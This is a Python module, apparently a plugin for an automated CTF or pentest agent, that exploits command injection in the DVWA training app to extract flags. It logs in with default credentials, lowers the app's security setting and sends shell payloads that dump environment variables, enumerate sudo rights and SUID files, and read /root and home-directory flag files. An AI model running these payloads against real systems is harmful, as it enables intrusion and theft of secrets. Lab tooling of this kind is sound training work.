#!/usr/bin/env python3
"""
DVWA skill: log in, lower security, exploit command injection, extract flags.

Runs entirely over HTTP (login form -> cookie -> exec endpoint), so it works
without a browser. Every payload output is searched for flag patterns.
"""
from __future__ import annotations

import html
import re
from typing import Any, Dict, List, Optional

from ..planner import Context, Skill
from ..protocol import Result

FLAG_RE = re.compile(r"ICSS\{[^}]+\}|FLAG\{[^}]+\}|flag\{[^}]+\}", re.IGNORECASE)
PRE_RE = re.compile(r"(?is)<pre>(.*?)</pre>")
TOKEN_RE = re.compile(r"user_token'\s+value='([^']+)'")

PAYLOADS: List[str] = [
    "127.0.0.1 -c 1; id; uname -a",
    "127.0.0.1 -c 1; cat /var/www/html/hackable/flags/fi.php",
    "127.0.0.1 -c 1; env",
    "127.0.0.1 -c 1; sudo -l 2>&1; find / -xdev -perm -4000 -type f 2>/dev/null | head -n 15",
    '127.0.0.1 -c 1; find / -xdev -newermt "2026-01-01" -type f 2>/dev/null | grep -vE "^/(proc|sys|dev|run)" | head -n 40',
    '127.0.0.1 -c 1; grep -rEl "ICSS[{]|flag[{]" /var/www /etc /opt /home /srv /tmp /usr/local /var/log 2>/dev/null | head -n 10',
    "127.0.0.1 -c 1; cat /root/flag.txt /home/*/user.txt /flag /flag.txt 2>&1",
]


class DvwaSkill(Skill):
    name = "dvwa_exploit"
    description = "Login to DVWA, force low security, exploit command injection, extract flags."
    max_steps = 30

    def __init__(self, username: str = "admin", password: str = "password"):
        self.username = username
        self.password = password
        self._state = "login_get"
        self._token: Optional[str] = None
        self._payload_i = 0
        self._failures = 0
        self._login_retries = 0
        self.found_flags: List[str] = []

    # ----------------------------------------------------------------- helpers
    def _base(self, ctx: Context) -> str:
        return (ctx.fact("base_url") or f"http://{ctx.target}").rstrip("/")

    def _abort(self) -> bool:
        return self._state == "done" or self._failures >= 3

    # ------------------------------------------------------------------- hooks
    def propose(self, ctx: Context) -> Optional[Dict[str, Any]]:
        if self._abort():
            return None
        if ctx.fact("web_app") != "dvwa":
            return None
        base = self._base(ctx)

        if self._state == "login_get":
            return {"tool": "http_get", "target": f"{base}/login.php"}
        if self._state == "login_post":
            data = {
                "username": self.username,
                "password": self.password,
                "Login": "Login",
                "user_token": self._token or "",
            }
            return {"tool": "http_post", "target": f"{base}/login.php", "params": {"url": f"{base}/login.php", "data": data}}
        if self._state == "setup_get":
            return {"tool": "http_get", "target": f"{base}/setup.php"}
        if self._state == "setup_post":
            data = {"create_db": "Create / Reset Database", "user_token": self._token or ""}
            return {"tool": "http_post", "target": f"{base}/setup.php", "params": {"url": f"{base}/setup.php", "data": data}}
        if self._state == "security":
            return {"tool": "http_cookie_set", "target": base, "params": {"name": "security", "value": "low"}}
        if self._state == "exec_open":
            return {"tool": "http_get", "target": f"{base}/vulnerabilities/exec/"}
        if self._state == "payload":
            payload = PAYLOADS[self._payload_i]
            data = {"ip": payload, "Submit": "Submit"}
            return {
                "tool": "http_post",
                "target": f"{base}/vulnerabilities/exec/",
                "params": {"url": f"{base}/vulnerabilities/exec/", "data": data},
            }
        return None

    def observe(self, ctx: Context, result: Result) -> None:
        if result.status not in ("success",):
            self._failures += 1
            return
        self._failures = 0
        text = result.data.get("text", "") or ""

        if self._state == "login_get":
            m = TOKEN_RE.search(text)
            self._token = m.group(1) if m else ""
            self._state = "login_post"
            return

        if self._state == "login_post":
            if "Welcome" in text or "Logout" in text or "Command Injection" in text:
                self._state = "security"
            elif "create_db" in text or "Database Setup" in text:
                self._state = "setup_get"
            elif self._login_retries < 1:
                self._login_retries += 1
                self._state = "login_get"
            else:
                self._state = "done"
            return

        if self._state == "setup_get":
            m = TOKEN_RE.search(text)
            self._token = m.group(1) if m else ""
            self._state = "setup_post"
            return

        if self._state == "setup_post":
            self._state = "login_get"
            return

        if self._state == "security":
            self._state = "exec_open"
            return

        if self._state == "exec_open":
            self._state = "payload"
            return

        if self._state == "payload":
            m = PRE_RE.search(text)
            output = html.unescape(m.group(1)) if m else ""
            flags = FLAG_RE.findall(output) or FLAG_RE.findall(text)
            if flags:
                for f in flags:
                    if f not in self.found_flags:
                        self.found_flags.append(f)
                ctx.set_fact("flags", self.found_flags, source=self.name)
                ctx.set_fact("flag", self.found_flags[0], source=self.name)
                ctx.validator.add(
                    title=f"command_injection: flag extracted from exec output",
                    evidence=output[:1500],
                    proof_level=3,
                )
                self._state = "done"
                return
            self._payload_i += 1
            if self._payload_i >= len(PAYLOADS):
                self._state = "done"

    def done(self, ctx: Context) -> bool:
        return self._abort() or bool(self.found_flags)
